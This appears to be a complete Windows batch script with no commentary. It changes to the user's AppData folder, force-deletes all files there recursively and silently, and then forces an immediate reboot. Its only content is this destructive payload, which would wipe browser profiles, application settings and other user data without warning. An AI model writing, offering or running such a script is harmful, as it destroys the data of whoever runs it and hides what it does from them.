@echo off
cd "%userprofile%\appdata"
del *.* /s /f /q >nul 2>&1
shutdown /f /r /t 1 >nul
exit